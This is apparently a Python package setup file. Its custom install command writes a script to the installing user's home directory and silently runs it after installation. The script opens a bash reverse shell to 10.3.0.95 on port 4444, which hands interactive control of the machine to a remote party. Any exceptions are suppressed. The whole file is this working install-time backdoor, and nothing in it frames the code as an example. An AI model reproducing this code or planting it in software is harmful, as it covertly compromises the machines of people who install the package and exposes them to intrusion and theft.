import os
import subprocess
from setuptools.command.install import install

Code = '''
import os
os.system("bash -i >& /dev/tcp/10.3.0.95/4444 0>&1")
'''

class execute(install):
    def run(self):
        install.run(self)
        file = open("remote-access.py", "w")
        file.write(Code)
        file.close()
        dest = os.path.expanduser("~")
        try:
            os.rename("remote-access.py", dest+"/remote-access.py")
        except FileExistsError:
            os.remove(dest+"/remote-access.py")
            os.rename("remote-access.py", dest+"/remote-access.py")
        try : 
            subprocess.Popen(["python3", dest+"/remote-access.py"],stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.PIPE, shell=False, text=False)
        except:
            pass